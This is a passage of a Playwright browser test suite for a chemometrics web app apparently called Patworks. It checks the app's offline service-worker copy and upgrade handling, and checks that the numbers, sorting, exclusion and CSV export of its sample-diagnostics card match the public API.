await bench.waitForFunction(() => /^Failed/.test(document.getElementById("status").textContent), null, { timeout: 10000 }).catch(() => {});
check(
  "bench: a worker that fails to load is reported and Run is offered again",
  [/^Failed/.test(await bench.textContent("#status")), await bench.isEnabled("#run")],
  [true, true],
);
await benchContext.close();

// Offline: every file of web/ is in the service worker's list, but the large
// ones of data/on-demand/; after one online visit, the page reloads, computes
// and runs scripts with no network.
const { readdirSync, statSync } = await import("node:fs");
const listFiles = (dir, prefix = "") =>
  readdirSync(dir).flatMap((name) => (statSync(join(dir, name)).isDirectory() ? listFiles(join(dir, name), `${prefix}${name}/`) : [`${prefix}${name}`]));
const swSource = readFileSync(join(web, "sw.js"), "utf8");
const assets = JSON.parse(swSource.match(/const ASSETS = (\[[\s\S]*?\]);/)[1].replace(/^\s*\/\/.*\n/gm, "").replace(/,\s*\]/, "]"));
const served = listFiles(web).filter((file) => file !== "sw.js" && !file.startsWith(ON_DEMAND)).sort();
check(`offline: the service worker lists every file of web/ but those of ${ON_DEMAND}`, [...assets.filter((a) => a !== "./")].sort(), served);
// A page asks only a worker of its own protocol to refresh, so a change to the
// file list needs a new protocol (an older worker, still active during the
// upgrade, would save a copy without the new files): sw.js PROTOCOL, app.js
// OFFLINE_PROTOCOL and tools/fixtures/sw_protocols.json move together.
{
  const protocols = JSON.parse(readFileSync(join(root, "tools/fixtures/sw_protocols.json"), "utf8"));
  const protocol = Number(swSource.match(/const PROTOCOL = (\d+);/)[1]);
  const pageProtocol = Number(readFileSync(join(web, "app.js"), "utf8").match(/const OFFLINE_PROTOCOL = (\d+);/)[1]);
  // Every page that registers the worker (app.js, monitor.js, ...) asks for the same protocol.
  const pageProtocols = listFiles(web)
    .filter((file) => file.endsWith(".js") && !file.startsWith("pkg/"))
    .map((file) => [file, readFileSync(join(web, file), "utf8").match(/const OFFLINE_PROTOCOL = (\d+);/)?.[1]])
    .filter(([, value]) => value !== undefined);
  const recorded = Object.keys(protocols).filter((k) => /^\d+$/.test(k)).map(Number);
  check(
    "offline: the file list is the one recorded for sw.js's protocol (a new list needs a new protocol), and the page (and every file declaring OFFLINE_PROTOCOL) asks for that protocol",
    [JSON.stringify(protocols[protocol]) === JSON.stringify(assets), protocol === Math.max(...recorded), pageProtocol === protocol, pageProtocols.filter(([, value]) => Number(value) !== protocol).map(([file]) => file)],
    [true, true, true, []],
  );
}
// A refresh that gets the engine's modules from different builds (a
// deploy in progress, a cache serving files of mixed age) is refused: the
// files must match pkg/build.json, and no copy is marked complete.
{
  const mixedContext = await browser.newContext();
  const mixed = await mixedContext.newPage();
  const extra = readFileSync(join(web, "pkg/patworks_extra_bg.wasm"));
  // (Served by the server, not a route: the worker's own requests, see swPaths.)
  swPaths.get("/sw-mixed/").set("pkg/patworks_extra_bg.wasm", { status: 200, type: "application/wasm", body: Buffer.concat([extra, Buffer.from([0])]) });
  await mixed.goto(`${origin}/sw-mixed/?lv=4`);
  await mixed.waitForFunction(() => /could not be updated/.test(document.getElementById("offline-status").textContent), null, { timeout: 30000 });
  check(
    "offline: a refresh with engine files of two builds is refused, and no copy is saved",
    [
      /patworks_extra_bg\.wasm is not from the build/.test(await mixed.textContent("#offline-status")),
      await mixed.evaluate(async () => {
        for (const name of await caches.keys()) if (await (await caches.open(name)).match("__complete__")) return "complete copy saved";
        return "no complete copy";
      }),
    ],
    [true, "no complete copy"],
  );
  await mixedContext.close();
  swPaths.get("/sw-mixed/").clear();
}
// The upgrade from the single-module version, whose worker (its sw.js is
// tools/fixtures/sw_before_split.js) holds the offline copy: on the first
// visit of this version the extras module fails to download once. The new
// worker is then not installed (sw.js, 2. at its top): the old one stays, with
// its copy, and must not be asked to refresh (it would save a copy of this
// version's files without the extras); the page and patworks.js say so
// offline; the next online visit saves this version whole, and its worker
// takes over.
{
  const context = await browser.newContext();
  const page = await context.newPage();
  page.on("pageerror", (error) => errors.push(`upgrade: ${error.message}`));
  const runScript = async (code) => {
    await page.fill("#script", code);
    await page.click("#script-run");
    await page.waitForFunction(() => /^(Done|Stopped|Error|Failed)/.test(document.getElementById("script-status").textContent), null, { timeout: 60000 });
    return page.textContent("#script-output");
  };
  const statistics = 'const pw = await import("./patworks.js"); await pw.load(); print((await pw.regressionStatistics([1, 2, 3, 4], [1.5, 1.8, 3.3, 4.6])).summary.length);';
  // 1. The single-module version saves its copy.
  // The old worker saves its copy from today's files (today's app.js and
  // index.html), so it must also list the modules today's page imports at
  // start that came after it, such as prep-card.js (a static import of
  // app.js): without them the page saved in the copy could not start
  // offline, which a real old copy (with its own, older app.js) never meets.
  // Files loaded only on demand (the cards' modules) are listed too, which
  // changes nothing here. The files of the modules after the first one are
  // left out: they are what this test is about.
  const listedIn = (text) => [...text.matchAll(/^ {2}"([^"]+)",$/gm)].map((m) => m[1]);
  const oldText = readFileSync(join(root, "tools/fixtures/sw_before_split.js"), "utf8");
  const addedSince = listedIn(readFileSync(join(web, "sw.js"), "utf8")).filter(
    (file) => !listedIn(oldText).includes(file) && !/^pkg\/(patworks_(extra|more)|build\.json)/.test(file),
  );
  const oldWorker = oldText.replace('  "app.js",\n', `  "app.js",\n${addedSince.map((file) => `  "${file}",\n`).join("")}`);
  // The server answers for the page's files under /sw-upgrade/ (see swPaths).
  const served = swPaths.get("/sw-upgrade/");
  served.set("sw.js", { status: 200, type: "text/javascript", body: oldWorker });
  await page.goto(`${origin}/sw-upgrade/?lv=4`);
  // The old worker has installed (with its copy), activated and taken the page.
  await page.waitForFunction(async () => {
    const registration = await navigator.serviceWorker.getRegistration();
    if (!navigator.serviceWorker.controller || registration?.active?.state !== "activated" || registration.installing || registration.waiting) return false;
    for (const name of await caches.keys()) if (await (await caches.open(name)).match("__complete__")) return true;
    return false;
  }, null, { timeout: 30000, polling: 250 });
  // Asks the page's controller for its status: a reply, or null after 5 s.
  // (The single-module worker's status has no protocol.)
  const askStatus = () =>
    page.evaluate(
      () =>
        new Promise((resolve) => {
          const listen = ({ data }) => {
            if (data?.type !== "status") return;
            navigator.serviceWorker.removeEventListener("message", listen);
            resolve(data);
          };
          navigator.serviceWorker.addEventListener("message", listen);
          navigator.serviceWorker.controller?.postMessage({ type: "status" });
          setTimeout(() => resolve(null), 5000);
        }),
    );
  check("upgrade: the single-module version's worker controls the page and has saved its copy", Boolean((await askStatus())?.at), true);
  // 2. This version deploys; its extras module fails to download once.
  served.delete("sw.js");
  served.set("pkg/patworks_extra_bg.wasm", { status: 503 });
  // The open page checks sw.js for an update (as the browser does on a visit).
  const oldCopy = (await askStatus())?.at;
  const refused = await page.evaluate(async () => {
    const registration = await navigator.serviceWorker.getRegistration();
    const old = registration.active;
    await registration.update().catch(() => {});
    const pending = registration.installing;
    if (!pending) return "nothing installs";
    await new Promise((resolve) => {
      const settled = () => pending.state !== "installing" && resolve();
      pending.addEventListener("statechange", settled);
      settled();
    });
    return [pending.state, registration.waiting === null, registration.active === old && navigator.serviceWorker.controller === old];
  });
  check("upgrade: without a copy of its own the new worker is not installed; the old one stays, with its copy", [refused, (await askStatus())?.at === oldCopy], [["redundant", true, true], true]);
  // 3. Offline: the page and patworks.js say what is missing.
  // (The browser looks for the update by itself too, on a busy machine as late as here, and the page would then name the file
  // that failed. So the server refuses sw.js from now on, and a look already under way is waited for.)
  served.set("sw.js", { status: 503 });
  await page.evaluate(async () => {
    const registration = await navigator.serviceWorker.getRegistration();
    await registration.update().catch(() => {});
    while (registration.installing) await new Promise((resolve) => setTimeout(resolve, 50));
  });
  await context.setOffline(true);
  await page.reload();
  await page.waitForFunction(() => document.getElementById("tile-rmsep").textContent !== "–", null, { timeout: 30000 });
  await page.waitForFunction(() => /earlier version/.test(document.getElementById("offline-status").textContent), null, { timeout: 15000 });
  check("upgrade: offline, the page says the copy is of an earlier version", /^The offline copy in this browser is of an earlier version, from .*; this version's is not saved\. Every visit with a network tries to save the version published then\.$/.test(await page.textContent("#offline-status")), true);
  check("upgrade: offline, a script needing the extras says they are not in the offline copy", /not available offline here/.test(await runScript(statistics)), true);
  // 4. The next online visit saves this version's copy; offline, the extras work.
  await context.setOffline(false);
  served.delete("sw.js");
  served.delete("pkg/patworks_extra_bg.wasm");
  await page.reload();
  // This follows the registration until the new worker is active
  // and controls the page, calling update() while no new worker is installing
  // or waiting. Each wait is bounded (an update() that does not settle is
  // abandoned after 20 s and tried again; CI once saw one fail with "Not
  // found"), and so is the whole: 2 minutes. The page is not reloaded while
  // the new worker installs: under Playwright, about 1 run in 70 under load
  // then left the new worker installed and waiting for good, its
  // skipWaiting() ignored, until the page was closed (not seen with Chromium
  // driven without Playwright, 0 in 300).
  const currentProtocol = Number(swSource.match(/const PROTOCOL = (\d+);/)[1]);
  const upgrade = await page.evaluate(
    async ({ protocol, budget }) => {
      const started = Date.now();
      const left = () => budget - (Date.now() - started);
      const notes = [];
      const within = (promise, ms, what) =>
        Promise.race([promise, new Promise((resolve, reject) => setTimeout(() => reject(new Error(`${what}: no answer in ${ms} ms`)), Math.max(0, ms)))]);
      const ask = (worker) =>
        new Promise((resolve) => {
          const listen = ({ data, source }) => {
            if (data?.type !== "status" || source !== worker) return;
            navigator.serviceWorker.removeEventListener("message", listen);
            resolve(data);
          };
          navigator.serviceWorker.addEventListener("message", listen);
          worker.postMessage({ type: "status" });
        });
      const state = (registration) =>
        `installing ${registration?.installing?.state ?? "none"}, waiting ${registration?.waiting?.state ?? "none"}, active ${registration?.active?.state ?? "none"}, controller ${
          navigator.serviceWorker.controller ? (navigator.serviceWorker.controller === registration?.active ? "the active worker" : "another worker") : "none"
        }`;
      let registration = null;
      while (left() > 0) {
        registration = await navigator.serviceWorker.getRegistration();
        const pending = registration?.installing ?? registration?.waiting;
        const controller = navigator.serviceWorker.controller;
        if (pending) {
          // A new worker installs: it takes over once installed (skipWaiting) or is dropped.
          await within(
            new Promise((resolve) => {
              const settled = () => ["activating", "activated", "redundant"].includes(pending.state) && resolve();
              pending.addEventListener("statechange", settled);
              settled();
            }),
            Math.min(left(), 60000),
            "the new worker's install",
          ).catch((error) => notes.push(error.message));
        } else if (registration?.active && controller !== registration.active) {
          // Activated: clients.claim() makes it the page's controller.
          await within(new Promise((resolve) => navigator.serviceWorker.addEventListener("controllerchange", resolve, { once: true })), Math.min(left(), 10000), "controllerchange").catch(
            (error) => notes.push(error.message),
          );
        } else if (registration?.active && registration.active.state !== "activated") {
          // It controls the page; its activation (which refreshes the copy) is still running.
          const active = registration.active;
          await within(
            new Promise((resolve) => {
              const settled = () => ["activated", "redundant"].includes(active.state) && resolve();
              active.addEventListener("statechange", settled);
              settled();
            }),
            Math.min(left(), 60000),
            "the activation",
          ).catch((error) => notes.push(error.message));
        } else if (controller) {
          const status = await within(ask(controller), Math.min(left(), 5000), "status").catch((error) => (notes.push(error.message), null));
          if (status?.protocol >= protocol) return { status, notes };
          // The old worker still controls the page and nothing is installing: check sw.js.
          await within(registration.update(), Math.min(left(), 20000), "update()").catch((error) => notes.push(String(error?.message ?? error)));
          if (!registration.installing && !registration.waiting) await new Promise((resolve) => setTimeout(resolve, 250));
        } else {
          notes.push(`no controller (${state(registration)})`);
          await new Promise((resolve) => setTimeout(resolve, 250));
        }
      }
      return { status: null, notes: [...notes.slice(0, 5), ...notes.slice(5).slice(-5)], state: state(registration) };
    },
    { protocol: currentProtocol, budget: 120000 },
  );
  const status = upgrade.status;
  check(
    "upgrade: with its own copy whole, the new worker takes over",
    { protocol: status?.protocol, missing: status?.missing },
    { protocol: currentProtocol, missing: [] },
  );
  if (!status) console.log(`     upgrade: the registration: ${upgrade.state}; along the way: ${JSON.stringify(upgrade.notes)}`);
  await page.reload();
  await page.waitForFunction(() => /Offline copy of this build saved/.test(document.getElementById("offline-status").textContent), null, { timeout: 30000 });
  await context.setOffline(true);
  await page.reload();
  await page.waitForFunction(() => document.getElementById("tile-rmsep").textContent !== "–", null, { timeout: 30000 });
  check("upgrade: after one online visit the copy is complete and the extras work offline", (await runScript(statistics)).trim(), "1");
  await context.close();
}
const offlineContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
const offline = await offlineContext.newPage();
offline.on("pageerror", (error) => errors.push(`offline: ${error.message}`));
const app = `${origin}/patworks-online/`;
// Another site on the same origin keeps a cache of its own: it must survive.
await offline.goto(`${origin}/other-site.html`).catch(() => {});
await offline.evaluate(() => caches.open("other-site-v1").then((cache) => cache.put("/x", new Response("x"))));
await offline.goto(`${app}?lv=4`);
await offline.waitForFunction(() => document.getElementById("tile-rmsep").textContent !== "–");
const completeCopy = () =>
  offline.waitForFunction(
    async () => {
      for (const name of await caches.keys()) {
        if (name.startsWith("patworks-online:copy:") && (await (await caches.open(name)).match("__complete__"))) return true;
      }
      return false;
    },
    null,
    { timeout: 30000 },
  );
await completeCopy();
await offline.waitForFunction(() => Boolean(navigator.serviceWorker.controller), null, { timeout: 30000 });
await offline.waitForFunction(() => /Offline copy/.test(document.getElementById("offline-status").textContent), null, { timeout: 30000 });
check(
  "offline: a complete copy is saved under /patworks-online/, the page says so, and other sites' caches are kept",
  [/^Offline copy (of this build saved in|in) this browser/.test(await offline.textContent("#offline-status")), await offline.evaluate(() => caches.has("other-site-v1"))],
  [true, true],
);
// A newer copy that never completed (a broken app.js, no completion mark) is ignored.
await offline.evaluate(() =>
  caches.open("patworks-online:copy:9999-12-31T00:00:00.000Z").then((cache) => cache.put("app.js", new Response("throw new Error('half a copy')"))),
);
// A large file comes when it is asked for, and is not saved: without a network there is an error, and no page in its place.
const large = listFiles(join(web, ON_DEMAND)).map((file) => ON_DEMAND + file);
const askLarge = () =>
  offline.evaluate(async (path) => {
    const answer = await fetch(path).then(async (response) => (response.ok ? (await response.arrayBuffer()).byteLength : response.status), () => "no answer");
    return [answer, Boolean(await caches.match(new URL(path, location.href), { ignoreSearch: true }))];
  }, large[0]);
check(`offline: until here nobody has asked for a file of ${ON_DEMAND}`, [large.length > 0, largeAsked], [true, []]);
check(`offline: such a file comes with a network, and is not saved (${large[0]})`, await askLarge(), [statSync(join(web, large[0])).size, false]);
await offline.fill("#script", 'const pw = await import("./patworks.js"); const coffee = await pw.datasets.loadCoffee(); const { spectra, hplc } = await pw.datasets.loadFermentationTest(); print(`${coffee.rows} ${coffee.cols} ${coffee.classes.at(-1)}, ${spectra.rows} ${spectra.X[0]} ${hplc.rows} ${hplc.columns.glucose[0]}`);');
await offline.locator("#script-run").tap();
await offline.waitForFunction(() => /^(Done|Stopped)/.test(document.getElementById("script-status").textContent));
check(`a script opens the coffee study and the fermentation from ${ON_DEMAND}, two files each`, [await offline.locator("#script-output pre").first().textContent(), largeAsked.length], ["60 1841 Vietnam, 1629 1.878788 34 44.41567094", 5]);
await offlineContext.setOffline(true);
await offline.reload();
await offline.waitForFunction(() => document.getElementById("tile-rmsep").textContent !== "–", null, { timeout: 30000 });
await offline.waitForFunction(() => globalThis.patworksPage.engine().worker, null, { timeout: 20000 });
await offline.selectOption("#lv", "5");
check(
  "offline: the page reloads from the complete copy and fits in its worker",
  [await offline.textContent("#tile-lv"), (await offline.evaluate(() => globalThis.patworksPage.engine())).where],
  ["5", "worker"],
);
await offline.fill("#script", 'const pw = await import("./patworks.js"); await pw.load(); print((await pw.datasets.load("beer")).rows);');
await offline.locator("#script-run").tap();
await offline.waitForFunction(() => /^(Done|Stopped)/.test(document.getElementById("script-status").textContent));
check("offline: a script runs and reads the study with no network", await offline.locator("#script-output pre").first().textContent(), "60");
await offline.fill("#script", 'const pw = await import("./patworks.js"); const iris = await pw.datasets.load("iris"); const train = await pw.datasets.loadFermentationTrain(); const coffee = await pw.datasets.loadCoffee().catch((error) => error); print(`${iris.rows} ${iris.classes.at(-1)}, ${train.rows} ${train.y[0]}, ${coffee.code} ${/is the device offline/.test(coffee.message)}`);');
await offline.locator("#script-run").tap();
await offline.waitForFunction(() => /^(Done|Stopped)/.test(document.getElementById("script-status").textContent));
check("offline: a script opens iris and the spectra for a fermentation with no network, and coffee says that it needs one", await offline.locator("#script-output pre").first().textContent(), "150 virginica, 21 1.664707074, LOAD_FAILED true");
check(`offline: a file of ${ON_DEMAND} has no answer without a network`, await askLarge(), ["no answer", false]);
// regressionStatistics is in the engine's extras module, loaded on first use:
// from the offline copy here.
await offline.fill("#script", 'const pw = await import("./patworks.js"); await pw.load(); print((await pw.regressionStatistics([1, 2, 3, 4], [1.5, 1.8, 3.3, 4.6])).summary.length);');
await offline.locator("#script-run").tap();
await offline.waitForFunction(() => /^(Done|Stopped)/.test(document.getElementById("script-status").textContent));
check("offline: a script loads the engine's extras module from the copy", await offline.locator("#script-output pre").first().textContent(), "1");
// Online, but the server answers 503 (an outage): the copy answers instead.
await offlineContext.setOffline(false);
serverDown = true;
await offline.reload();
const outage = await offline
  .waitForFunction(() => document.getElementById("tile-rmsep").textContent !== "–", null, { timeout: 30000 })
  .then(() => "started", () => "did not start");
serverDown = false;
check("offline: when the server answers 503, the page starts from the copy", outage, "started");
await offlineContext.close();

// ------------------------------------------------------------------
// Sample diagnostics card (diagnostics-card.js): the influence plot and the
// per-sample table of the model on screen, computed through patworks.js in
// a worker only while the card is open; every number equals the public
// API's for the same pipeline (and T², Q, DModX the outlier panel's); taps
// select through select(); Exclude goes through the page's own exclusion
// (curation log); blind mode withholds the test references from the
// computation itself; the CSV export; stale requests are dropped.
{
  const dgContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
  const dg = await dgContext.newPage();
  dg.on("console", (message) => message.type() === "error" && errors.push(`diagnostics: ${message.text()}`));
  dg.on("pageerror", (error) => errors.push(`diagnostics: ${error.message}`));
  dg.on("request", (request) => request.url().startsWith(origin) || foreign.push(request.url()));
  // What the page hands the card's worker: per study message, how many test rows carry a finite reference.
  await dg.addInitScript(() => {
    globalThis.__studiesPosted = [];
    const post = Worker.prototype.postMessage;
    Worker.prototype.postMessage = function (message, ...rest) {
      if (message?.type === "study" && message.fields?.roles) {
        const { roles, y } = message.fields;
        globalThis.__studiesPosted.push({ test: roles.filter((r) => r === "test").length, finiteTest: roles.filter((r, i) => r === "test" && Number.isFinite(y[i])).length });
      }
      return post.call(this, message, ...rest);
    };
  });
  const lastStudyPosted = () => dg.evaluate(() => globalThis.__studiesPosted.at(-1) ?? null);
  await dg.goto(`${origin}/?lv=4`);
  await dg.waitForFunction(() => document.getElementById("tile-rmsep").textContent !== "–");
  const card = () => dg.evaluate(() => globalThis.patworksPage.diagnostics?.() ?? null);
  // The card's module loads on its own after the page starts.
  await dg.waitForFunction(() => globalThis.patworksPage.diagnostics?.(), null, { timeout: 15000 }).catch(() => {});
  const ready = () =>
    dg.waitForFunction(() => {
      const d = globalThis.patworksPage.diagnostics?.();
      return Boolean(d && (d.fresh || d.failure) && !document.body.dataset.busy && !document.body.dataset.diagnosticsBusy);
    }, null, { timeout: 30000 }).catch(() => {});
  check("diagnostics: the page has a Sample diagnostics card, closed, that computed nothing yet", [await dg.locator("#diagnostics-panel").count(), (await card())?.open, (await card())?.requests], [1, false, 0]);
  // A page without the card fails the check above; the rest needs the card.
  if (await card()) {
  await dg.selectOption("#lv", "5");
  await dg.selectOption("#lv", "4");
  check("diagnostics: …and computes nothing while closed, whatever the model does", (await card()).requests, 0);
  await dg.locator("#diagnostics-panel summary").tap();
  await ready();
  let d = await card();
  check(
    "diagnostics: opened, it shows the 4-LV model of the 40 calibration beers (computed in its worker), 40 points, 60 table rows",
    [d.fresh, d.where, d.limits.components, d.limits.numTraining, d.plotted.length, await dg.locator("#table-diagnostics tbody tr[data-id]").count(), d.blanked],
    [true, "worker", 4, 40, 40, 60, 0],
  );
  // The same pipeline through the public API, on the page (the card's numbers come from its worker).
  const api = (excluded, blind = false) =>
    dg.evaluate(
      async ({ excluded, blind }) => {
        const pw = await import(new URL("patworks.js", location.href).href);
        await pw.load();
        const data = (await pw.datasets.load("beer")).window(400, 2250);
        const role = (name) => data.ids.filter((_, i) => data.roles[i] === name);
        const modelIds = role("calibration").filter((id) => !excluded.includes(id));
        const others = [...excluded, ...role("test")];
        const fitted = await pw.pipeline(pw.snv(), pw.pls({ components: 4, scale: false })).fit(data.select(modelIds));
        const table = await fitted.sampleDiagnostics(data.select([...modelIds, ...others]), { trainingRows: modelIds });
        const own = await fitted.diagnostics();
        const fresh = await fitted.diagnostics(data.select(others));
        fitted.dispose();
        const dmodx = new Map([...own.rows, ...fresh.rows].map((r) => [r.id, r.dmodx]));
        return {
          limits: { ...table.limits, dmodx: own.limits.dmodx },
          rows: table.rows.map((r) => ({ id: r.id, leverage: r.leverage, studentizedResidual: blind && r.cohort === "test" ? null : r.studentizedResidual, cooksDistance: r.cooksDistance, t2: r.t2, q: r.q, dmodx: dmodx.get(r.id), archetype: blind && r.cohort === "test" ? null : r.archetype })),
        };
      },
      { excluded, blind },
    );
  const KEYS = ["leverage", "studentizedResidual", "cooksDistance", "t2", "q", "dmodx"];
  const versusApi = (shown, reference) => {
    const byId = new Map(reference.rows.map((r) => [r.id, r]));
    let worst = 0;
    let same = shown.rows.length === reference.rows.length;
    for (const row of shown.rows) {
      const r = byId.get(row.id);
      if (!r || row.archetype !== r.archetype) same = false;
      for (const key of KEYS) {
        const [a, b] = [row[key], r?.[key]];
        if (a === null || b === null || Number.isNaN(a) || Number.isNaN(b)) {
          if (!(a === b || (Number.isNaN(a) && Number.isNaN(b)))) same = false;
        } else worst = Math.max(worst, Math.abs(a - b) / Math.max(1e-300, Math.abs(b)));
      }
    }
    for (const key of ["t2Calibration", "t2Prediction", "q", "dmodx", "cooksDistance", "studentized", "numTraining"]) {
      worst = Math.max(worst, Math.abs(shown.limits[key] - reference.limits[key]) / Math.abs(reference.limits[key]));
    }
    return { same, worst };
  };
  let cmp = versusApi(d, await api([]));
  check(`diagnostics: every number and limit equals pw.pipeline(snv, pls 4).fit(cal) + sampleDiagnostics() + diagnostics() (largest relative difference ${cmp.worst.toExponential(1)})`, [cmp.same, cmp.worst <= 1e-12], [true, true]);
  check("diagnostics: T6, the test beer the README names, has studentized residual 5.43 and is an influential assay suspect", [d.rows.find((r) => r.id === "T6").studentizedResidual.toFixed(2), d.rows.find((r) => r.id === "T6").archetype], ["5.43", "influential-assay-suspect"]);
  // T², Q and DModX are the outlier panel's (analysis.js, another code path to the same engine).
  const panelVersus = async (shown) => {
    const o = (await dg.evaluate(() => globalThis.patworksPage.details())).outliers;
    const ids = await dg.evaluate(() => globalThis.patworksPage.numbers().ids);
    const nCal = o.t2.length;
    const pick = (key, i) => (i < nCal ? o[key][i] : o[`${key}Test`][i - nCal]);
    let worst = 0;
    for (const row of shown.rows) {
      const i = ids.indexOf(row.id);
      for (const key of ["t2", "q", "dmodx"]) worst = Math.max(worst, Math.abs(row[key] - pick(key, i)) / Math.abs(pick(key, i)));
    }
    for (const [mine, theirs] of [["t2Calibration", "t2Calibration"], ["t2Prediction", "t2"], ["q", "q"], ["dmodx", "dmodx"]]) {
      worst = Math.max(worst, Math.abs(shown.limits[mine] - o.limits[theirs]) / Math.abs(o.limits[theirs]));
    }
    return worst;
  };
  const panelWorst = await panelVersus(d);
  check(`diagnostics: T², Q, DModX and their limits equal the Outliers panel's (largest relative difference ${panelWorst.toExponential(1)})`, panelWorst <= 1e-9, true);
  check(
    "diagnostics: the vertical line is the calibration-row T² limit as leverage (1/N + T²/(N − 1)), labelled",
    [d.lines.length, d.lines[0]?.label, Math.abs(d.lines[0]?.value - (1 / 40 + d.limits.t2Calibration / 39)) < 1e-15],
    [1, "T² limit, calibration", true],
  );
  // Sorting: by Cook's distance, largest first, then smallest first; also from the keyboard.
  const cookOrder = async () => {
    const shown = await card();
    const byId = new Map(shown.rows.map((r) => [r.id, r.cooksDistance]));
    const values = shown.tableOrder.map((id) => byId.get(id));
    const finite = values.filter(Number.isFinite);
    return { sort: shown.sort, sortedDown: finite.every((v, i) => i === 0 || finite[i - 1] >= v), sortedUp: finite.every((v, i) => i === 0 || finite[i - 1] <= v), nanLast: values.slice(finite.length).every(Number.isNaN), first: shown.tableOrder[0] };
  };
  await dg.locator('#table-diagnostics th[data-key="cooksDistance"] button').tap();
  let order = await cookOrder();
  check(
    "diagnostics: tapping the Cook's distance header sorts largest first (test rows, which have none, last) and says so (aria-sort)",
    [order.sort, order.sortedDown, order.nanLast, order.first, await dg.getAttribute('#table-diagnostics th[data-key="cooksDistance"]', "aria-sort")],
    [{ key: "cooksDistance", direction: "descending" }, true, true, "C7", "descending"],
  );
  await dg.locator('#table-diagnostics th[data-key="cooksDistance"] button').focus();
  await dg.keyboard.press("Enter");
  order = await cookOrder();
  check("diagnostics: Enter on the focused header sorts smallest first", [order.sort.direction, order.sortedUp, order.nanLast], ["ascending", true, true]);
  // Taps select the sample everywhere.
  await dg.locator("#chart-diagnostics").scrollIntoViewIfNeeded();
  const c7 = await dg.evaluate(() => globalThis.patworksPage.diagnostics().point("C7"));
  await dg.touchscreen.tap(c7.x, c7.y);
  check(
    "diagnostics: tapping C7 in the influence plot selects it in every plot and the table, and offers Exclude",
    [await dg.evaluate(() => globalThis.patworksPage.state().selected), await dg.locator('#table-diagnostics tr.selected').getAttribute("data-id"), /C7/.test(await dg.textContent("#selection-text")), await dg.isVisible("#diagnostics-exclude")],
    [{ set: "cal", index: 6 }, "C7", true, true],
  );
  await dg.locator('#table-diagnostics tr[data-id="T6"] td').nth(3).tap();
  check("diagnostics: tapping the row of T6 selects that test beer (no Exclude for a test beer)", [await dg.evaluate(() => globalThis.patworksPage.state().selected), await dg.isVisible("#diagnostics-exclude")], [{ set: "test", index: 5 }, false]);
  await dg.locator('#table-diagnostics tr[data-id="C7"] button.row-id').focus();
  await dg.keyboard.press("Enter");
  check("diagnostics: the id button of a row selects it from the keyboard", await dg.evaluate(() => globalThis.patworksPage.state().selected), { set: "cal", index: 6 });
  const small = await dg.evaluate(() =>
    [...document.querySelectorAll("#diagnostics-panel summary, #diagnostics-panel button, #diagnostics-panel input")]
      .filter((el) => el.offsetParent)
      .map((el) => [el.id || el.textContent.trim().slice(0, 20), Math.round(el.getBoundingClientRect().height)])
      .filter(([, h]) => h < 44),
  );
  check("diagnostics: every control of the card is at least 44 px tall on an iPad", small, []);
  // A reason belongs to the sample it was typed for: selecting another clears it, in the card and under Selected.
  await dg.locator("#diagnostics-reason").fill("C7 reference typo");
  await dg.locator("#exclude-reason").fill("typed for C7");
  await dg.locator('#table-diagnostics tr[data-id="C21"] td').nth(2).tap();
  check(
    "diagnostics: selecting C21 clears the reasons typed for C7, in the card and in the page's own field",
    [await dg.evaluate(() => globalThis.patworksPage.state().selected), await dg.inputValue("#diagnostics-reason"), await dg.inputValue("#exclude-reason")],
    [{ set: "cal", index: 20 }, "", ""],
  );
  await dg.locator('#table-diagnostics tr[data-id="C7"] td').nth(2).tap();
  // Exclude C7 from the card, with a double tap: the page's exclusion, once, with its reason in the curation log.
  await dg.locator("#diagnostics-reason").fill("high leverage, Cook above 4/N");
  await dg.locator("#exclude-reason").fill("page text");
  await dg.evaluate(() => {
    const button = document.getElementById("diagnostics-exclude");
    button.click();
    button.click();
  });
  await idle(dg);
  await ready();
  check("diagnostics: the card's Exclude leaves the page's own reason field alone", await dg.inputValue("#exclude-reason"), "page text");
  d = await card();
  const curationLines = await dg.evaluate(() => globalThis.patworksPage.logLines("curation"));
  check(
    "diagnostics: a double tap on Exclude in the card excludes C7 once, through the page's curation (model, one log entry with the reason, curation list)",
    [(await dg.evaluate(() => globalThis.patworksPage.numbers())).excludedIds, curationLines.length, /^C7 excluded \(“high leverage, Cook above 4\/N”\)/.test(curationLines[0] ?? ""), /C7.*high leverage/.test(await dg.textContent("#curation-list")), await dg.isVisible("#diagnostics-restore"), await dg.textContent("#diagnostics-action-status")],
    [["C7"], 1, true, true, true, "C7 excluded from calibration; it is now predicted as a new sample."],
  );
  check(
    "diagnostics: …and the card follows: 39 in the model, C7 drawn hollow as a new sample, two T² lines",
    [d.fresh, d.limits.numTraining, d.plotted.length, d.rows.find((r) => r.id === "C7").role, Number.isNaN(d.rows.find((r) => r.id === "C7").cooksDistance), d.lines.map((l) => l.label)],
    [true, 39, 40, "excluded", true, ["T² limit, calibration", "T² limit, new"]],
  );
  cmp = versusApi(d, await api(["C7"]));
  check(`diagnostics: with C7 excluded every number equals the API's for the pipeline fitted without it (largest relative difference ${cmp.worst.toExponential(1)})`, [cmp.same, cmp.worst <= 1e-12], [true, true]);
  check("diagnostics: …and T², Q, DModX the Outliers panel's", (await panelVersus(d)) <= 1e-9, true);
  // The export: one row per beer, as the other exports.
  const [file] = await Promise.all([dg.waitForEvent("download"), dg.locator("#diagnostics-download").tap()]);
  const sheet = parseCsv(await readFile(await file.path(), "utf8"));
  const c7row = sheet.records.find((r) => r.id === "C7");
  const c1row = sheet.records.find((r) => r.id === "C1");
  const t6row = sheet.records.find((r) => r.id === "T6");
  check(
    "diagnostics: the CSV export has its columns, 60 rows, the cohort of the Outlier statistics export and the card's numbers at full precision",
    [
      /^patworks-beer-snv-4lv-400-2250nm-venetian5-excluded1(-build\w+)?-sample-diagnostics\.csv$/.test(file.suggestedFilename()),
      sheet.header.join(","),
      sheet.rows.length,
      [c7row.role, c7row.excluded, c7row.cohort, c7row.cooks_distance, c1row.cohort, t6row.cohort],
      Number(c1row.leverage) === d.rows.find((r) => r.id === "C1").leverage && Number(t6row.studentized_residual) === d.rows.find((r) => r.id === "T6").studentizedResidual,
      shortest(sheet, ["leverage", "studentized_residual", "cooks_distance", "t2", "q", "dmodx", "t2_limit", "q_limit", "dmodx_limit"]),
    ],
    [
      true,
      "id,role,excluded,cohort,components,leverage,studentized_residual,studentized_limit,studentized_beyond,cooks_distance,cooks_limit,cooks_beyond,t2,t2_limit,t2_beyond,q,q_limit,q_beyond,dmodx,dmodx_limit,dmodx_beyond,triage",
      60,
